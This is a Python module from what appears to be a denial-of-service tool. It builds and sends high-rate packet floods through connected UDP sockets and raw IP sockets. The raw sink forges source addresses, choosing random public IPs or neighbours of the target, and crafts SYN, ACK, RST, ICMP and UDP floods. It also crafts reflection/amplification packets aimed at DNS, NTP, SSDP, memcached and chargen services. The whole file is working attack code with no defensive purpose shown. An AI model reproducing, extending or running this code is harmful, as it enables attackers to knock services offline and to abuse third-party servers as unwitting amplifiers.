"""Packet sinks and pool builders.

Two fast paths are implemented:

* ``udp`` - ordinary connected UDP socket, the kernel builds headers/checksums.
  Fastest for non-spoofed UDP floods.
* ``raw`` - ``IPPROTO_RAW`` socket with ``IP_HDRINCL``; complete pre-built IP
  packets are sent via ``sendmmsg``. Required for spoofing and amplification.

A portable ``plain`` fallback loops ``socket.send`` when ``sendmmsg`` is not
available.
"""

from __future__ import annotations

import ctypes
import ipaddress
import random
import socket
from dataclasses import dataclass
from typing import Any

from engines.packet import frames
from engines.packet.mmsg import SendMMsg, is_blocking_error
from utils.packet import local_ip


@dataclass
class SinkConfig:
    vector: str
    target_ip: str
    port: int
    source_ip: str | None
    spoof: bool
    payload_size: int
    pool_size: int
    batch: int
    seed: int
    rate: float = 0.0
    qname: str = ""


class BaseSink:
    raw = False
    frame_len = 0
    bytes_per_packet = 0

    def __init__(self, config: SinkConfig) -> None:
        self.config = config
        self.sock: socket.socket | None = None
        self.sender = SendMMsg(config.batch)
        self.buffer: Any = None
        self.window = config.pool_size
        self.buffer_len = 0
        self.fallback = not SendMMsg.available()

    def open(self) -> None:
        raise NotImplementedError

    def close(self) -> None:
        if self.sock is not None:
            self.sock.close()
            self.sock = None

    def send(self, start: int, count: int) -> tuple[int, int]:
        if self.sock is None:
            raise RuntimeError("sink is not open")
        if self.fallback:
            sent = 0
            try:
                for index in range(count):
                    offset = ((start + index) % self.window) * self.frame_len
                    if self.sock.send(self.buffer[offset : offset + self.frame_len]):
                        sent += 1
            except BlockingIOError:
                return sent, socket.EAGAIN
            except OSError as exc:
                return sent, exc.errno or 0
            return sent, 0
        return self.sender.send(self.sock.fileno(), start, count)


class UDPSink(BaseSink):
    """Non-spoofed UDP; payloads share one buffer."""

    def __init__(self, config: SinkConfig) -> None:
        super().__init__(config)
        self.frame_len = max(1, min(config.payload_size, 1400))
        self.bytes_per_packet = self.frame_len + 28
        self.window = 1

    def build(self) -> None:
        self.buffer = ctypes.create_string_buffer(bytes(self.frame_len), self.frame_len)
        self.buffer_len = self.frame_len
        self.sender.bind_single(self.buffer, self.frame_len)

    def open(self) -> None:
        self.build()
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 * 1024 * 1024)
        sock.connect((self.config.target_ip, self.config.port))
        sock.send(self.buffer[0 : self.frame_len])
        sock.setblocking(False)
        self.sock = sock


class RawSink(BaseSink):
    """Spoof-capable raw IP sink with pre-built frame pool."""

    raw = True

    def __init__(self, config: SinkConfig) -> None:
        super().__init__(config)
        self.rng = random.Random(config.seed)
        self.sender = SendMMsg(config.pool_size + config.batch)
        self.source_ip = config.source_ip or local_ip(config.target_ip)
        self.bytes_per_packet = 0
        self.kind = self._kind()
        self.frame_len = 20 + self._segment_len()

    def _kind(self) -> str:
        if self.config.vector == "amplification":
            return self.config.vector
        return self.config.vector

    def _spoof_source(self) -> str:
        target = ipaddress.ip_address(self.config.target_ip)
        if target.is_private:
            network = ipaddress.ip_network(f"{target}/24", strict=False)
            while True:
                candidate = str(network.network_address + self.rng.randint(2, 254))
                if candidate != self.config.target_ip:
                    return candidate
        return frames.random_public_ip(self.rng)

    def _segment_len(self) -> int:
        if self.config.vector in {"syn", "ack", "rst"}:
            return 20
        if self.config.vector == "icmp":
            return 8 + min(self.config.payload_size, 1400)
        if self.config.vector == "udp":
            return 8 + min(self.config.payload_size, 1400)
        service = self.config.vector
        probe = frames.payload_for(service, self.rng, self.config.payload_size, self.config.qname)
        return 8 + len(probe)

    def _build_frame(self) -> bytes:
        cfg = self.config
        amp = cfg.vector in {"dns", "ntp", "ssdp", "memcached", "chargen"}
        if amp:
            source = self.source_ip
        elif cfg.spoof:
            source = cfg.source_ip or self._spoof_source()
        else:
            source = self.source_ip
        src = socket.inet_aton(source)
        dst = socket.inet_aton(cfg.target_ip)
        sport = self.rng.randint(1024, 65535)
        ident = self.rng.randrange(65536)
        vector = cfg.vector
        if vector == "syn":
            segment = frames.tcp_syn_segment(sport, cfg.port, self.rng.randrange(1 << 32), src, dst)
            packet = frames.ip_packet(dst, socket.IPPROTO_TCP, segment, src=src, ident=ident)
        elif vector == "ack":
            segment = frames.ack_segment(
                sport, cfg.port, self.rng.randrange(1 << 32), self.rng.randrange(1 << 32), src, dst
            )
            packet = frames.ip_packet(dst, socket.IPPROTO_TCP, segment, src=src, ident=ident)
        elif vector == "rst":
            segment = frames.rst_segment(sport, cfg.port, self.rng.randrange(1 << 32), src, dst)
            packet = frames.ip_packet(dst, socket.IPPROTO_TCP, segment, src=src, ident=ident)
        elif vector == "icmp":
            payload = bytes(min(cfg.payload_size, 1400))
            segment = frames.icmp_echo(payload, self.rng.randrange(65536), self.rng.randrange(65536))
            packet = frames.ip_packet(dst, socket.IPPROTO_ICMP, segment, src=src, ident=ident)
        elif vector == "udp":
            payload = bytes(min(cfg.payload_size, 1400))
            segment = frames.udp_segment(sport, cfg.port, payload, src, dst)
            packet = frames.ip_packet(dst, socket.IPPROTO_UDP, segment, src=src, ident=ident)
        else:
            payload = frames.payload_for(vector, self.rng, cfg.payload_size, cfg.qname)
            source_port = 1900 if vector == "ssdp" else sport
            segment = frames.udp_segment(source_port, cfg.port, payload, src, dst)
            packet = frames.ip_packet(dst, socket.IPPROTO_UDP, segment, src=src, ident=ident)
        self.bytes_per_packet = len(packet)
        return packet

    def build(self) -> None:
        window = self.config.pool_size
        batch = self.config.batch
        total = window + batch
        self.buffer = ctypes.create_string_buffer(self.frame_len * total)
        self.buffer_len = self.frame_len * total
        first: list[bytes] = []
        for index in range(window):
            packet = self._build_frame()
            start = index * self.frame_len
            self.buffer[start : start + self.frame_len] = packet
            if index < batch:
                first.append(packet)
        for index in range(batch):
            start = (window + index) * self.frame_len
            self.buffer[start : start + self.frame_len] = first[index]
        self.window = window
        self.sender.bind_buffer(self.buffer, self.frame_len, window)

    def open(self) -> None:
        self.build()
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 * 1024 * 1024)
        sock.connect((self.config.target_ip, 0))
        sock.send(self.buffer[0 : self.frame_len])
        sock.setblocking(False)
        self.sock = sock


def make_sink(config: SinkConfig) -> BaseSink:
    if config.vector != "udp":
        return RawSink(config)
    return UDPSink(config)


def error_is_blocking(errno: int) -> bool:
    return is_blocking_error(errno)
